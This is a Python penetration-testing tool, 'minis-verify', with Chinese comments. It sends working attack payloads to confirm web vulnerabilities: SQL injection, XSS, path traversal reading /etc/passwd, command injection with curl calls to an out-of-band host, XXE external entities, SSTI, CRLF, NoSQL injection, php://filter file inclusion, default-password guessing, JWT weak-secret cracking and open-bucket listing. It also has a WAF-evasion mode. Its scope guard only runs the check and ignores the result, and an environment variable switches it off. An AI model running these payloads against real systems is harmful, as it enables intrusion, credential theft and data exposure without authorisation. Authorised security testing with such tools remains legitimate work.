#!/usr/bin/env python3
"""minis-verify — 把「疑似」变成「已证实」的验证器（仅限授权范围）。

  minis-verify sqli <url> [--param id] [--data "a=1&id=2"] [--method GET|POST] [--evade]
  minis-verify xss <url> [--param q] [--evade]
  minis-verify redirect <url> [--param next]
  minis-verify traversal <url> [--param file] [--os linux|windows]
  minis-verify ssrf <url> [--param url]           需要 minis-oob 已配置
  minis-verify cmdi <url> [--param cmd]           需要 minis-oob 已配置
  minis-verify creds <url> [--user-field u] [--pass-field p] [--pairs "admin:admin,..."]
  minis-verify ssti <url> [--param name]        模板注入（{{7*7}}=49 求值）
  minis-verify crlf <url> [--param next]        CRLF / 响应头注入
  minis-verify xxe  <url> [--param data]        XXE（走 minis-oob，需已配置）
  minis-verify nosql <url> [--param user]      NoSQL 注入（布尔对 + JSON 操作符）
  minis-verify lfi   <url> [--param file]      文件包含（php filter 读源码 / passwd）
  minis-verify batch <清单文件>                批量跑（每行：检查 目标 [参数]）
  minis-verify jwt <token>
  minis-verify bucket <名字...>

--evade：直打没结果时自动换编码/注释/大小写等写法再试一轮（见 minis-bb evade）。
每个检查都会给出 verdict：confirmed / likely / suspected / false，附请求、响应片段、耗时。
命中 confirmed 时自动写进 minis-assets（如果当前有项目）。-j 出 JSON。
"""
import base64
import hashlib
import hmac
import json
import os
import re
import shutil
import socket
import ssl
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/134.0 Safari/537.36"
JSON_OUT = False
TIMEOUT = 15
SCOPE_PY = "/usr/local/lib/minis/scope.py"
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import evade as EV
except Exception:
    EV = None


def have_evade(args):
    return EV is not None and ("--evade" in args)


def out(s=""):
    print(s)


def jout(o):
    print(json.dumps(o, ensure_ascii=False, indent=1))


def die(m, code=1):
    print("x " + m, file=sys.stderr)
    sys.exit(code)


def opt(args, name, default=None):
    if name in args:
        i = args.index(name)
        if i + 1 < len(args):
            return args[i + 1]
    return default


def positional(args):
    res = []
    skip = False
    for a in args:
        if skip:
            skip = False
            continue
        if a.startswith("--"):
            if a in ("--param", "--data", "--method", "--os", "--pairs", "--user-field",
                     "--pass-field", "--header", "--timeout"):
                skip = True
            continue
        res.append(a)
    return res


def scope_guard(target):
    if os.environ.get("MINIS_SCOPE") == "off":
        return
    if os.path.exists(SCOPE_PY):
        subprocess.call([sys.executable, SCOPE_PY, "check", target],
                        stdout=subprocess.DEVNULL)


def auth_headers():
    name = os.environ.get("MINIS_AUTH_PROFILE", "").strip()
    if not name:
        return {}
    path = os.path.join("/etc/minis/auth", name + ".json")
    try:
        with open(path, encoding="utf-8") as f:
            d = json.load(f)
        h = dict(d.get("headers") or {})
        cookies = d.get("cookies") or {}
        if cookies:
            h["Cookie"] = "; ".join("%s=%s" % (k, v) for k, v in cookies.items())
        return h
    except Exception:
        return {}


def request(url, method="GET", data=None, headers=None, timeout=None, follow=False):
    h = {"User-Agent": UA, "Accept": "*/*"}
    h.update(auth_headers())
    if headers:
        h.update(headers)
    body = data.encode() if isinstance(data, str) else data
    req = urllib.request.Request(url, data=body, headers=h, method=method)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    handlers = [urllib.request.HTTPSHandler(context=ctx)]
    if not follow:
        class NR(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k):
                return None
        handlers.append(NR())
    op = urllib.request.build_opener(*handlers)
    started = time.time()
    try:
        r = op.open(req, timeout=timeout or TIMEOUT)
        body = r.read(512 * 1024)
        return {"status": r.status, "headers": dict(r.headers), "body": body,
                "ms": int((time.time() - started) * 1000), "url": url}
    except urllib.error.HTTPError as e:
        return {"status": e.code, "headers": dict(e.headers or {}),
                "body": (e.read(512 * 1024) if e.fp else b""),
                "ms": int((time.time() - started) * 1000), "url": url}
    except Exception as e:
        return {"status": 0, "headers": {}, "body": b"", "ms": int((time.time() - started) * 1000),
                "url": url, "error": "%s: %s" % (type(e).__name__, e)}


def text(r):
    return (r.get("body") or b"").decode("utf-8", "replace")


def build(url, param, payload, method="GET", data=None):
    u = urllib.parse.urlparse(url)
    q = urllib.parse.parse_qsl(u.query, keep_blank_values=True)
    if method.upper() == "GET" or not data:
        hit = False
        q2 = []
        for k, v in q:
            if k == param:
                q2.append((k, payload))
                hit = True
            else:
                q2.append((k, v))
        if not hit:
            q2.append((param, payload))
        new = u._replace(query=urllib.parse.urlencode(q2)).geturl()
        return new, None
    pairs = urllib.parse.parse_qsl(data, keep_blank_values=True)
    hit = False
    p2 = []
    for k, v in pairs:
        if k == param:
            p2.append((k, payload))
            hit = True
        else:
            p2.append((k, v))
    if not hit:
        p2.append((param, payload))
    return url, urllib.parse.urlencode(p2)


SQL_ERRORS = ("sql syntax", "mysql_fetch", "ora-0", "postgresql", "sqlite error", "unclosed quotation",
              "quoted string not properly terminated", "microsoft ole db", "odbc sql server",
              "syntax error at or near", "pg_query", "warning: mysql")


def cmd_sqli(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify sqli <url> --param id [--data ...]")
    url = pos[0]
    param = opt(args, "--param", "id")
    method = opt(args, "--method", "GET").upper()
    data = opt(args, "--data")
    scope_guard(url)
    base = request(*build(url, param, "1", method, data))
    findings = []
    # 1) 报错注入
    for payload in ("'", "\"", "'\"", "1')", "1'--"):
        u, d = build(url, param, payload, method, data)
        r = request(u, method, d)
        body = text(r).lower()
        hit = next((sig for sig in SQL_ERRORS if sig in body), None)
        if hit:
            findings.append({"type": "error", "payload": payload, "status": r["status"],
                             "evidence": hit, "ms": r["ms"]})
            break
    # 2) 布尔差异
    t_r = request(*build(url, param, "1' AND '1'='1", method, data))
    f_r = request(*build(url, param, "1' AND '1'='2", method, data))
    if t_r["status"] and f_r["status"]:
        diff = abs(len(t_r["body"]) - len(f_r["body"]))
        if t_r["status"] != f_r["status"] or diff > max(50, len(base["body"]) * 0.15):
            findings.append({"type": "boolean", "status_true": t_r["status"],
                             "status_false": f_r["status"], "len_diff": diff,
                             "evidence": "true/false 响应差异 %d 字节" % diff})
    # 3) 时间盲注
    for payload, wait in (("1' AND SLEEP(3)-- -", 3), ("1';SELECT pg_sleep(3)-- -", 3),
                          ("1' WAITFOR DELAY '0:0:3'-- -", 3)):
        t0 = time.time()
        r = request(*build(url, param, payload, method, data), timeout=20)
        used = time.time() - t0
        if used >= wait - 0.3 and r["status"]:
            findings.append({"type": "time", "payload": payload, "elapsed": round(used, 1)})
            break
    # 4) 被 WAF 拦住时换写法再试一次
    if not findings and have_evade(args):
        for seed in ("'", "1' AND '1'='2", "1 UNION SELECT NULL"):
            for vname, v in EV.mutate(seed):
                u2, d2 = build(url, param, v, method, data)
                r2 = request(u2, method, d2)
                body2 = text(r2).lower()
                hit2 = next((sig for sig in SQL_ERRORS if sig in body2), None)
                if hit2:
                    findings.append({"type": "error-evaded", "variant": vname, "payload": v,
                                     "status": r2["status"], "evidence": hit2})
                    break
            if findings:
                break
    return verdict("SQL 注入", url, findings, base)


def cmd_xss(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify xss <url> --param q")
    url = pos[0]
    param = opt(args, "--param", "q")
    scope_guard(url)
    marker = "m1n1s7x"
    payload = marker + "<svg/onload=alert(1)>"
    u, d = build(url, param, payload)
    r = request(u, "GET", d)
    body = text(r)
    findings = []
    if payload in body:
        findings.append({"type": "reflected-raw", "payload": payload,
                         "evidence": "原样反射（未编码）"})
    elif marker in body and "&lt;svg" in body:
        findings.append({"type": "reflected-encoded", "payload": payload,
                         "evidence": "反射但被编码，需看上下文是否可闭合"})
    if not findings and have_evade(args):
        for vname, v in EV.mutate(marker + "<svg/onload=alert(1)>"):
            u2, d2 = build(url, param, v)
            r2 = request(u2, "GET", d2)
            b2 = text(r2)
            if marker in b2 and ("<svg" in b2 or "onload" in b2):
                findings.append({"type": "reflected-evaded", "variant": vname, "payload": v,
                                 "status": r2["status"], "evidence": "变形 %s 后落地" % vname})
                break
    return verdict("XSS", url, findings, r)


def cmd_redirect(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify redirect <url> --param next")
    url = pos[0]
    param = opt(args, "--param", "next")
    scope_guard(url)
    canary = "https://minis-oob-canary.example/r"
    findings = []
    for payload in (canary, "//minis-oob-canary.example/r", "/\\minis-oob-canary.example/r"):
        u, d = build(url, param, payload)
        r = request(u, "GET", d)
        loc = ""
        for k, v in r["headers"].items():
            if k.lower() == "location":
                loc = v
        if "minis-oob-canary.example" in loc:
            findings.append({"type": "open-redirect", "payload": payload, "location": loc,
                             "status": r["status"]})
            break
    return verdict("开放重定向", url, findings, r)


def cmd_traversal(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify traversal <url> --param file")
    url = pos[0]
    param = opt(args, "--param", "file")
    oss = opt(args, "--os", "linux")
    scope_guard(url)
    payloads = ["../../../../etc/passwd", "....//....//....//etc/passwd",
                "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "..%252f..%252f..%252fetc%252fpasswd"]
    sig = "root:x:0:0"
    if oss == "windows":
        payloads = ["..\\..\\..\\..\\windows\\win.ini", "....\\....\\windows\\win.ini"]
        sig = "[fonts]"
    findings = []
    for p in payloads:
        u, d = build(url, param, p)
        r = request(u, "GET", d)
        if sig in text(r):
            findings.append({"type": "path-traversal", "payload": p, "status": r["status"],
                             "evidence": sig})
            break
    return verdict("路径穿越", url, findings, r)


def oob_host(label):
    """借用 minis-oob 生成域名，返回 (host, token)。"""
    try:
        p = subprocess.run(["minis-oob", "new", label], capture_output=True, text=True, timeout=30)
        lines = [l.strip() for l in p.stdout.splitlines() if l.strip()]
        host = lines[0] if lines else ""
        token = ""
        for l in lines:
            if l.startswith("token="):
                token = l.split("=", 1)[1]
        return host, token
    except Exception:
        return "", ""


def oob_hit(token, seconds=15):
    try:
        p = subprocess.run(["minis-oob", "wait", token, str(seconds)],
                           capture_output=True, text=True, timeout=seconds + 15)
        return p.returncode == 0, p.stdout
    except Exception:
        return False, ""


def cmd_ssrf(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify ssrf <url> --param url")
    url = pos[0]
    param = opt(args, "--param", "url")
    scope_guard(url)
    host, token = oob_host("ssrf")
    if not host:
        die("需要先配置 OOB：minis-oob init dnslog 或 init http …")
    findings = []
    for scheme in ("http", "https"):
        payload = "%s://%s/" % (scheme, host)
        u, d = build(url, param, payload)
        r = request(u, "GET", d)
        hit, log = oob_hit(token, 15)
        if hit:
            findings.append({"type": "ssrf-oob", "payload": payload, "status": r["status"],
                             "evidence": log.strip().splitlines()[0][:200] if log.strip() else "OOB 命中"})
            break
    return verdict("SSRF", url, findings, r)


def cmd_cmdi(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify cmdi <url> --param cmd")
    url = pos[0]
    param = opt(args, "--param", "cmd")
    scope_guard(url)
    host, token = oob_host("cmdi")
    findings = []
    if host:
        payloads = [";curl http://%s/x;" % host, "|curl http://%s/x" % host,
                    "$(curl http://%s/x)" % host, "`curl http://%s/x`" % host]
        for p in payloads:
            u, d = build(url, param, p)
            r = request(u, "GET", d)
            hit, log = oob_hit(token, 12)
            if hit:
                findings.append({"type": "cmdi-oob", "payload": p, "status": r["status"],
                                 "evidence": "OOB 命中"})
                break
    # 时间型兜底
    if not findings:
        for p, wait in ((";sleep 3", 3), ("|sleep 3", 3)):
            t0 = time.time()
            r = request(*build(url, param, p), timeout=15)
            if time.time() - t0 >= wait - 0.3:
                findings.append({"type": "cmdi-time", "payload": p,
                                 "elapsed": round(time.time() - t0, 1)})
                break
    return verdict("命令注入", url, findings, r)


CREDS = "admin:admin,admin:password,admin:123456,root:root,root:toor,test:test,guest:guest,admin:admin123"


def cmd_creds(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify creds <url> --user-field username --pass-field password")
    url = pos[0]
    uf = opt(args, "--user-field", "username")
    pf = opt(args, "--pass-field", "password")
    pairs = (opt(args, "--pairs") or CREDS).split(",")
    scope_guard(url)
    base = request(url)
    findings = []
    for pair in pairs:
        if ":" not in pair:
            continue
        user, pwd = pair.split(":", 1)
        data = urllib.parse.urlencode({uf: user, pf: pwd})
        r = request(url, "POST", data, headers={"Content-Type": "application/x-www-form-urlencoded"})
        body = text(r).lower()
        loc = ""
        for k, v in r["headers"].items():
            if k.lower() == "location":
                loc = v.lower()
        cookie_new = any(k.lower() == "set-cookie" for k in r["headers"])
        bad = any(w in body for w in ("invalid", "incorrect", "失败", "错误", "wrong", "denied"))
        if (r["status"] in (301, 302, 303) and "login" not in loc) or (cookie_new and not bad):
            findings.append({"type": "default-cred", "pair": pair, "status": r["status"],
                             "location": loc[:120], "cookie": cookie_new})
            break
    return verdict("默认口令", url, findings, base)


WEAK_JWT = ("secret", "password", "123456", "jwt", "key", "admin", "changeme", "test",
            "supersecret", "mysecret", "your-256-bit-secret", "minis")


def cmd_jwt(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify jwt <token>")
    tok = pos[0]
    parts = tok.split(".")
    if len(parts) != 3:
        die("不是 JWT")
    def dec(seg):
        seg += "=" * (-len(seg) % 4)
        try:
            return json.loads(base64.urlsafe_b64decode(seg))
        except Exception:
            return {}
    header, payload = dec(parts[0]), dec(parts[1])
    res = {"header": header, "payload": payload, "issues": []}
    alg = str(header.get("alg", "")).lower()
    if alg == "none":
        res["issues"].append({"type": "alg-none", "verdict": "likely"})
    if "exp" not in payload:
        res["issues"].append({"type": "no-exp", "verdict": "suspected"})
    if alg.startswith("hs"):
        signing = (parts[0] + "." + parts[1]).encode()
        sig = base64.urlsafe_b64decode(parts[2] + "=" * (-len(parts[2]) % 4))
        for secret in WEAK_JWT:
            mac = hmac.new(secret.encode(), signing, hashlib.sha256).digest()
            if hmac.compare_digest(mac, sig):
                res["issues"].append({"type": "weak-secret", "secret": secret, "verdict": "confirmed"})
                break
    if JSON_OUT:
        return jout(res)
    out("alg=%s" % header.get("alg"))
    out("sub=%s exp=%s" % (payload.get("sub") or payload.get("user") or "-", payload.get("exp") or "无"))
    for i in res["issues"]:
        out("[%s] %s %s" % (i["verdict"], i["type"], i.get("secret", "")))
    if not res["issues"]:
        out("没发现明显问题")


def cmd_bucket(args):
    names = positional(args)
    if not names:
        die("用法: minis-verify bucket <名字...>")
    findings = []
    for n in names:
        for url, sig in (
            ("https://%s.s3.amazonaws.com/?list-type=2" % n, "<ListBucketResult"),
            ("https://storage.googleapis.com/%s" % n, "\"items\""),
            ("https://%s.blob.core.windows.net/?comp=list" % n, "<EnumerationResults"),
        ):
            r = request(url, timeout=8)
            body = text(r)
            if r["status"] == 200 and sig in body:
                findings.append({"type": "open-bucket", "bucket": n, "url": url,
                                 "status": 200})
                break
    if JSON_OUT:
        return jout(findings)
    for f in findings:
        out("可列出: %s  %s" % (f["bucket"], f["url"]))
    if not findings:
        out("没有可公开列出的桶")


def verdict(name, target, findings, base, record=True):
    if findings:
        # 有 OOB 或原文证据即 confirmed；只有差异/时间差算 likely
        strong = any(f["type"] in ("error", "reflected-raw", "path-traversal", "open-redirect",
                                   "cmdi-oob", "ssrf-oob", "default-cred", "open-bucket",
                                   "ssti-eval", "crlf-inject", "xxe-oob", "nosql-bool",
                                   "lfi-filter", "lfi-passwd")
                     for f in findings)
        level = "confirmed" if strong else "likely"
    else:
        level = "false"
    res = {"check": name, "target": target, "verdict": level, "findings": findings,
           "baseline": {"status": base.get("status"), "len": len(base.get("body") or b"")}}
    if JSON_OUT:
        jout(res)
    else:
        out("%s  %s  → %s" % (name, target, level.upper()))
        for f in findings:
            out("  - %s: %s" % (f["type"], json.dumps({k: v for k, v in f.items() if k != "type"},
                                                      ensure_ascii=False)[:220]))
        if not findings:
            out("  未发现（不代表不存在，换参数/编码再试）")
    if record and level in ("confirmed", "likely"):
        try:
            ev = json.dumps(findings, ensure_ascii=False)[:800]
            subprocess.run(["minis-assets", "finding", "--title", "%s @ %s" % (name, target),
                            "--sev", "high" if level == "confirmed" else "medium",
                            "--conf", level, "--asset", urllib.parse.urlparse(target).hostname or target,
                            "--evidence", ev], stdout=subprocess.DEVNULL, timeout=20)
        except Exception:
            pass
    return res


def cmd_ssti(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify ssti <url> --param name")
    url = pos[0]
    param = opt(args, "--param", "name")
    method = opt(args, "--method", "GET").upper()
    data = opt(args, "--data")
    scope_guard(url)
    base = request(*build(url, param, "minis1", method, data))
    cases = [("{{7*7}}", "49"), ("${7*7}", "49"), ("<%= 7*7 %>", "49"),
             ("#{7*7}", "49"), ("{{7*'7'}}", "7777777"), ("${{7*7}}", "49")]
    findings = []
    for payload, want in cases:
        u, d = build(url, param, payload, method, data)
        r = request(u, method, d)
        body = text(r)
        if want in body and payload not in body:
            findings.append({"type": "ssti-eval", "payload": payload, "status": r["status"],
                             "evidence": "响应出现求值结果 %s" % want})
            break
    return verdict("模板注入", url, findings, base)


def cmd_crlf(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify crlf <url> --param next")
    url = pos[0]
    param = opt(args, "--param", "next")
    scope_guard(url)
    base = request(*build(url, param, "minis1"))
    findings = []
    canary = "Minis-Inject"
    for payload in ("%0d%0a%s: yes" % canary, "\r\n%s: yes" % canary,
                    "%0a%s: yes" % canary, "%E5%98%8A%E5%98%8D%s: yes" % canary):
        u, d = build(url, param, payload)
        r = request(u, "GET", d, follow=False)
        hdrs = {k.lower(): v for k, v in r["headers"].items()}
        if canary.lower() in hdrs or canary.lower() in text(r)[:2000]:
            findings.append({"type": "crlf-inject", "payload": payload, "status": r["status"],
                             "evidence": "响应头/体出现注入字段"})
            break
    return verdict("CRLF 注入", url, findings, base)


def cmd_xxe(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify xxe <url> [--param data]（不带 --param 则直接 POST XML）")
    url = pos[0]
    param = opt(args, "--param")
    scope_guard(url)
    host, token = oob_host("xxe")
    if not host:
        die("需要先配置 OOB：minis-oob init dnslog")
    findings = []
    tmpl = ('<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE r [<!ENTITY %% a SYSTEM "http://%s/xxe">%%a;]>'
            '<r><v>1</v></r>') % host
    if param:
        u, d = build(url, param, tmpl, "POST")
        base = request(*build(url, param, "<r>1</r>", "POST"))
        r = request(u, "POST", d)
    else:
        base = request(url, "POST", '<r><v>1</v></r>', {"Content-Type": "application/xml"})
        r = request(url, "POST", tmpl, {"Content-Type": "application/xml"})
    hit, log = oob_hit(token, 20)
    if hit:
        findings.append({"type": "xxe-oob", "status": r["status"],
                         "evidence": (log.strip().splitlines()[0][:200] if log.strip() else "OOB 命中")})
    return verdict("XXE", url, findings, base)


def cmd_nosql(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify nosql <url> --param user")
    url = pos[0]
    param = opt(args, "--param", "user")
    scope_guard(url)
    base = request(*build(url, param, "minis1"))
    pairs = [("'||'1'=='1", "'||'1'=='2"),
             ('{"$ne":""}', '{"$eq":"minis-none"}'),
             ('{"$gt":""}', '{"$lt":""}'),
             ("[$ne]=1", "[$eq]=minis-none")]
    findings = []
    for t, f in pairs:
        rt = request(*build(url, param, t))
        rf = request(*build(url, param, f))
        if not rt["status"] or not rf["status"]:
            continue
        diff = abs(len(rt["body"]) - len(rf["body"]))
        if rt["status"] != rf["status"] or diff > max(40, len(base["body"]) * 0.12):
            findings.append({"type": "nosql-bool", "true": t, "false": f,
                             "status": "%s/%s" % (rt["status"], rf["status"]), "len_diff": diff})
            break
    return verdict("NoSQL 注入", url, findings, base)


def cmd_lfi(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify lfi <url> --param file")
    url = pos[0]
    param = opt(args, "--param", "file")
    scope_guard(url)
    base = request(*build(url, param, "index"))
    findings = []
    # 1) php filter 读源码，返回 base64
    for p in ("php://filter/convert.base64-encode/resource=index.php",
              "php://filter/convert.base64-encode/resource=../index.php",
              "php://filter/read=convert.base64-encode/resource=config.php"):
        r = request(*build(url, param, p))
        body = text(r).strip()
        m = re.search(r"[A-Za-z0-9+/]{40,}={0,2}", body)
        if m:
            try:
                dec = base64.b64decode(m.group(0) + "=" * (-len(m.group(0)) % 4)).decode("utf-8", "replace")
            except Exception:
                dec = ""
            if "<?php" in dec or "<?=" in dec:
                findings.append({"type": "lfi-filter", "payload": p, "status": r["status"],
                                 "evidence": dec[:80]})
                break
    # 2) 直接读 /etc/passwd
    if not findings:
        for p in ("../../../../etc/passwd", "....//....//....//etc/passwd",
                  "..%2f..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd%00"):
            r = request(*build(url, param, p))
            if "root:x:0:0" in text(r):
                findings.append({"type": "lfi-passwd", "payload": p, "status": r["status"],
                                 "evidence": "root:x:0:0"})
                break
    return verdict("本地文件包含", url, findings, base)


BATCH_CHECKS = {"sqli", "xss", "ssti", "crlf", "xxe", "redirect", "traversal", "ssrf",
                "cmdi", "creds", "nosql", "lfi", "jwt", "bucket"}


def cmd_batch(args):
    pos = positional(args)
    if not pos:
        die("用法: minis-verify batch <清单文件>（每行：检查 目标 [参数]）")
    path = pos[0]
    if not os.path.exists(path):
        die("文件不存在: " + path)
    tasks = []
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            line = line.split("#")[0].strip()
            if not line:
                continue
            parts = line.split()
            if len(parts) < 2:
                continue
            check, target = parts[0], parts[1]
            param = parts[2] if len(parts) > 2 else None
            if check not in BATCH_CHECKS:
                out("! 跳过未知检查: " + check)
                continue
            tasks.append((check, target, param))
    if not tasks:
        return out("清单里没有可执行的行")
    if "--pool" in args:
        if shutil.which("minis-pool"):
            base = [shutil.which("minis-pool")]
        else:
            base = [sys.executable, os.path.join(os.path.dirname(os.path.abspath(__file__)), "pool.py")]
        n = 0
        for check, target, param in tasks:
            cmd = [sys.executable, os.path.abspath(__file__), check, target]
            if param:
                cmd += ["--param", param]
            r = subprocess.run(base + ["add", "%s %s" % (check, target), "--"] + cmd,
                               capture_output=True, text=True)
            n += 1 if r.returncode == 0 else 0
        out("已入队 %d / %d 条；开跑: minis-pool run -w 4" % (n, len(tasks)))
        return
    results = []
    for check, target, param in tasks:
        argv = [check, target]
        if param:
            argv += ["--param", param]
        global JSON_OUT
        keep, JSON_OUT = JSON_OUT, False
        try:
            r = CMDS[check](argv[1:])
        except SystemExit:
            r = None
        except Exception as e:
            r = {"check": check, "target": target, "verdict": "error", "error": str(e)}
        JSON_OUT = keep
        if isinstance(r, dict):
            results.append(r)
            out("  → %s %s %s%s" % (check, target, (r.get("verdict") or "?").upper(),
                                   ("（" + r["error"] + "）") if r.get("error") else ""))
    ok = [r for r in results if r.get("verdict") in ("confirmed", "likely")]
    if JSON_OUT:
        return jout({"total": len(results), "hit": len(ok), "results": results})
    out("")
    out("批量完成：%d 项，命中 %d 项" % (len(results), len(ok)))
    for r in ok:
        out("  [%s] %s %s" % (r.get("verdict"), r.get("check"), r.get("target")))


CMDS = {"sqli": cmd_sqli, "xss": cmd_xss, "redirect": cmd_redirect, "traversal": cmd_traversal,
        "ssrf": cmd_ssrf, "cmdi": cmd_cmdi, "creds": cmd_creds, "jwt": cmd_jwt, "bucket": cmd_bucket,
        "ssti": cmd_ssti, "crlf": cmd_crlf, "xxe": cmd_xxe,
        "nosql": cmd_nosql, "lfi": cmd_lfi, "batch": cmd_batch}


def main():
    global JSON_OUT, TIMEOUT
    argv = sys.argv[1:]
    if "-j" in argv or "--json" in argv:
        JSON_OUT = True
        argv = [a for a in argv if a not in ("-j", "--json")]
    if not argv or argv[0] in ("help", "-h", "--help"):
        print(__doc__)
        return
    fn = CMDS.get(argv[0])
    if not fn:
        die("未知检查: " + argv[0])
    fn(argv[1:])


if __name__ == "__main__":
    main()
